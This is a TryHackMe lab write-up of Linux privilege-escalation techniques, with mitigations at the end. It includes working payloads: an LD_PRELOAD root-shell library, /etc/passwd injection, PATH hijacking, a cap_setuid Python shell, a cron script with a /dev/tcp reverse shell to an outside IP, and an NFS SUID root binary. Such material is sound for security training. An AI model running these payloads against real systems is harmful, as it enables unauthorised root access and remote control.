# Linux Privilege Escalation — Sudo Abuse, SUID, PATH Hijacking, Capabilities, Cron, NFS & Automation

**Category:** Privilege Escalation (Linux)
**Platform:** TryHackMe

## Overview

Linux privilege escalation rarely relies on a single universal trick — it's a toolbox of techniques, each exploiting a different misconfiguration class: sudo rules, SUID binaries, PATH manipulation, Linux capabilities, cron jobs, and NFS export settings. This write-up documents each technique end-to-end with working payloads, plus the automated enumeration tools that make finding these misconfigurations fast and repeatable.

## 1. Sudo Abuse

**Enumeration:**
```bash
sudo -l
```
Lists every command the current user is permitted to run with `sudo`, and under what conditions (e.g. `NOPASSWD`). This is always the first command to run — many of the techniques below start from a `sudo -l` finding.

### Leveraging `LD_PRELOAD` Against an Allowed Binary

If `sudo -l` shows that `env_keep+=LD_PRELOAD` is set and any binary can be run via `sudo`, a malicious shared library can be injected to spawn a root shell regardless of which specific program is allowed.

**`shell.c`:**
```c
#include <stdio.h>
#include <sys/types.h>
#include <stdlib.h>

void _init() {
    unsetenv("LD_PRELOAD");
    setgid(0);
    setuid(0);
    system("/bin/bash");
}
```

**Compile as a shared object:**
```bash
gcc -fPIC -shared -o shell.so shell.c -nostartfiles
```

**Trigger it via any sudo-permitted binary (e.g. `find`):**
```bash
sudo LD_PRELOAD=$PWD/shell.so find
```
The `_init()` function runs automatically when the shared library is preloaded — before `find` itself ever executes — spawning a root shell (`setuid(0)`/`setgid(0)` succeed because the process is running as root via `sudo`).

## 2. SUID Binary Abuse

**Enumeration:**
```bash
find / -type f -perm -04000 -ls 2>/dev/null
```
Lists every binary with the **SUID** bit set (runs with its *owner's* privileges, not the invoking user's). Each result is cross-referenced against **GTFOBins** (`https://gtfobins.github.io/`) to check whether that specific binary has a documented privilege-escalation technique.

## 3. Direct `/etc/passwd` Manipulation (When Writable)

If `/etc/passwd` is directly writable by the current user, a new root-equivalent entry can simply be appended:

```bash
openssl passwd -1 -salt THM password1
```
Generates an MD5-crypt password hash compatible with the legacy `/etc/passwd` format.

```bash
vim /etc/passwd
```
Append the generated hash as a new (or modified) user line with UID/GID `0`, then switch to it:
```bash
su fathy
```
Entering `password1` at the prompt now authenticates as a fully privileged (UID 0) account.

## 4. PATH Hijacking

**Step 1 — Find a vulnerable SUID binary** that internally calls another program by name rather than absolute path:
```bash
find / -perm -4000 2>/dev/null
```
Example target: `/opt/path/mywhoami` — a SUID binary that internally invokes `whoami` without specifying `/usr/bin/whoami`.

**Step 2 — Prepend `/tmp` to `$PATH`** so it's searched before the system's real binary directories:
```bash
export PATH=/tmp:$PATH
echo $PATH
```

**Step 3 — Plant a malicious binary matching the expected command name:**
```bash
cd /tmp
echo "/bin/bash" > whoami
chmod 777 whoami
```

**Step 4 — Execute the vulnerable SUID binary:**
```bash
/opt/path/mywhoami
```
Because the SUID program resolves `whoami` via the (now attacker-controlled) `$PATH` instead of a hardcoded absolute path, it executes `/tmp/whoami` — the planted shell — **with the SUID binary's elevated privileges**.

**Step 5 — Verify:**
```bash
whoami
```

## 5. Linux Capabilities Abuse

**Step 1 — Enumerate binaries with special capabilities:**
```bash
getcap -r / 2>/dev/null
```
Example finding: `/usr/bin/python3.12 cap_setuid=ep` — the Python interpreter itself has been granted `cap_setuid`, letting it change its own UID without needing full root/SUID.

**Step 2 — Exploit the capability directly:**
```bash
/usr/bin/python3.12 -c 'import os; os.setuid(0); os.execl("/bin/sh", "sh", "-c", "reset; exec sh")'
```
`os.setuid(0)` succeeds because the capability grants that specific permission to the binary itself, independent of the invoking user's actual UID.

**Step 3 — Verify:**
```bash
id
```

## 6. Cron Job Abuse

**Step 1 — Start a listener on the attack machine:**
```bash
nc -nlvp 6666
```

**Step 2 — Enumerate all cron locations for writable/misconfigured scripts:**
```bash
cat /etc/crontab
ls -la /etc/cron.d/
cat /etc/cron.d/cleanup
ls -la /etc/cron.hourly/ /etc/cron.daily/ /etc/cron.weekly/ /etc/cron.monthly/
ls -la /var/spool/cron/crontabs/
```

**Step 3 — Overwrite a script referenced by a cron job (if writable), appending a reverse shell:**
```bash
#!/bin/bash
find /tmp -type f -mtime +1 -delete
find /var/tmp -type f -mtime +7 -delete
bash -i >& /dev/tcp/10.128.95.104/6666 0>&1
```

**Step 4 — Ensure it's executable:**
```bash
chmod +x /usr/local/bin/cleanup.sh
```

**Step 5 — Wait for the cron scheduler** to run the script on its defined schedule.

**Step 6 — Catch the shell and verify:**
```bash
id
whoami
```
If the cron job runs as root (very common for system-maintenance scripts), the reverse shell connects back with root privileges.

## 7. NFS Misconfiguration (`no_root_squash`)

By default, NFS maps the remote `root` user's UID to an unprivileged "nobody" account (`root_squash`) to prevent exactly this attack. If a share is exported with **`no_root_squash`**, a root-owned SUID binary created remotely retains root ownership on the target.

**Step 1 — Enumerate exported shares from the attacker machine:**
```bash
showmount -e <VICTIM_IP>
```

**Step 2 — Mount the vulnerable share:**
```bash
mkdir /tmp/nfsmount
mount -o rw <VICTIM_IP>:/opt/nfs /tmp/nfsmount
cd /tmp/nfsmount
```

**Step 3 — Write a minimal root-shell C program:**
```c
int main() {
    setgid(0);
    setuid(0);
    system("/bin/bash");
    return 0;
}
```

**Step 4 — Compile statically and set the SUID bit** (done from the attacker side, but because of `no_root_squash`, root ownership is preserved on the share):
```bash
gcc nfs.c -o nfs -w -static
chmod +s nfs
```

**Step 5 — Execute from the victim machine**, where the binary is now owned by root with the SUID bit set:
```bash
/opt/nfs/nfs
```

**Step 6 — Verify:**
```bash
id
whoami
```

## 8. Automated Enumeration Tools

Since the target's installed interpreters/tools vary (a Python-based tool is useless on a box with no Python), being comfortable with several options — not just one go-to script — matters:

| Tool | Purpose |
|---|---|
| **LinPEAS** | Automated script highlighting privilege-escalation paths across the system — misconfigurations, weak permissions, credentials, and more |
| **LinEnum** | Scripted local enumeration dumping system info, users, cron jobs, and SUID binaries in a readable report |
| **LES (Linux Exploit Suggester)** | Matches the kernel version against known CVEs and suggests applicable local privilege-escalation exploits |
| **Linux Smart Enumeration** | Adjustable-verbosity enumeration — starts quiet and reveals more detail as the verbosity level increases |
| **Linux Priv Checker** | Enumerates system info and automatically flags common privilege-escalation opportunities inline |

## Key Takeaways

- **`sudo -l` and SUID enumeration (`find ... -perm -04000`) should be the first two commands run on any Linux target** — they frequently surface the fastest path to root with minimal further work.
- **GTFOBins is indispensable** — rather than memorizing every binary's escalation technique, cross-referencing discovered SUID/sudo binaries against it turns enumeration results directly into exploitation steps.
- **PATH hijacking and capability abuse both exploit the same underlying principle**: a privileged process trusting something it shouldn't (an unqualified command name, or a capability scoped too broadly) rather than verifying it explicitly.
- **Cron and NFS misconfigurations are "patient" techniques** — cron requires waiting for the schedule to trigger, and NFS `no_root_squash` requires the attacker to already have network-level access to mount the share, but both bypass the need for any local exploit code execution on the target beyond planting a payload.
- **No single automated tool covers every scenario** — tool availability on the target (interpreter presence, execution permissions) should drive which enumeration script gets used, which is why familiarity with several (LinPEAS, LinEnum, LES, etc.) beats relying on just one.

## Mitigation

- Audit `sudoers` entries regularly; avoid `NOPASSWD` and environment-preserving flags (`env_keep+=LD_PRELOAD`) on any command, and prefer explicit, minimal command allow-lists over broad binary access.
- Regularly audit SUID/SGID binaries system-wide (`find / -perm -4000`) and remove the bit from anything that doesn't strictly require it.
- Ensure privileged programs call other executables via **absolute paths**, never relying on `$PATH` resolution, to eliminate PATH-hijacking risk.
- Audit `getcap -r /` output periodically; remove capabilities (especially `cap_setuid`, `cap_setgid`) from any binary that doesn't explicitly need them.
- Restrict write access to cron scripts and cron configuration directories to root only; monitor for unexpected modifications.
- Never export NFS shares with `no_root_squash` unless absolutely required, and restrict NFS exports to trusted, authenticated hosts only.
- Protect `/etc/passwd` and `/etc/shadow` with strict permissions and monitor for unauthorized modification.

## Tools Used

- `sudo -l`, `find`, `getcap`, `gcc`, `openssl`, `vim` — manual enumeration and exploitation
- `nc` (Netcat) — reverse shell catcher for cron exploitation
- `showmount`, `mount` — NFS enumeration and exploitation
- **LinPEAS**, **LinEnum**, **LES**, **Linux Smart Enumeration**, **Linux Priv Checker** — automated enumeration
- **GTFOBins** — cross-referencing discovered SUID/sudo binaries against known escalation techniques

---
*Write-up by Fathy Nasef — Red Team / Penetration Testing practice notes.*
